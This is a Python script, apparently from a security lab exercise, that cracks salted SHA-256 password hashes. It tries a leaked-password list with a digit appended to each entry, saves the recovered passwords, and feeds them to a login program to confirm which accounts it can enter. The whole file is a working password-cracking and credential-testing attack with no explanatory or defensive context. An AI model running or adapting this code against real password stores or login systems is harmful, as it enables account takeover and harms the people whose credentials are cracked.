import subprocess
import hashlib

username_open = open("gang")
username_read = username_open.read()
username_list = username_read.splitlines()

if "SkyRedFalcon914" in username_list:
    username_list.remove("SkyRedFalcon914")

if "ForestPurpleFalcon522" in username_list:
    username_list.remove("ForestPurpleFalcon522")

if "RiverPurpleEagle658" in username_list:
    username_list.remove("RiverPurpleEagle658")

if "StarRedWolf267" in username_list:
    username_list.remove("StarRedWolf267")

if "MountainBlueFalcon157" in username_list:
    username_list.remove("MountainBlueFalcon157")

username_set = set(username_list)

user_salt_dict = {}
user_salt_pass_dict = {}

with open('SaltedPWs', 'r') as file:
    for lines in file:
        if ',' in lines:
            salted_values = lines.split(',')
            user_salt_dict[salted_values[0]] = salted_values[1]
            fixed_pass_string = salted_values[2].replace("\n", "")
            user_salt_pass_dict[salted_values[0]] = fixed_pass_string

reverse_salt_pass_dict = {value : key for key, value in user_salt_pass_dict.items()}

password_open = open("PwnedPWs100k")
password_read = password_open.read()
password_list = password_read.splitlines()

exit_loops = False

guessed_pass_test = {}

for password in password_list:
    for i in range(0,10):
        password_used = password + str(i)
        for user in user_salt_dict:
            if user in username_set:
                h = hashlib.sha256()
                salt = user_salt_dict[user]
                password_tested_against = user_salt_pass_dict[user]
                guessed_password = salt + password_used
                h.update(bytes(guessed_password, 'utf-8'))
                hashed_guess = h.hexdigest()
                if hashed_guess == password_tested_against:
                    guessed_pass_test[user] = password_used
                    #print(user)
                    #print(password_used)

#print(guessed_pass_test)

with open("guessed_passwords", "w") as passwords_file:
    for users in guessed_pass_test:
        passwords_file.write("USERNAME: " + users + " PASSWORD: " + guessed_pass_test[users] + "\n")    

for username_value in guessed_pass_test:
    login_try = subprocess.run(["python3", "Login.pyc", username_value, guessed_pass_test[username_value]], capture_output=True)
    if b"successful" in login_try.stdout:
        print("USERNAME:")
        print(username_value)
        print("PASSWORD:")
        print(guessed_pass_test[username_value])

print("done!")
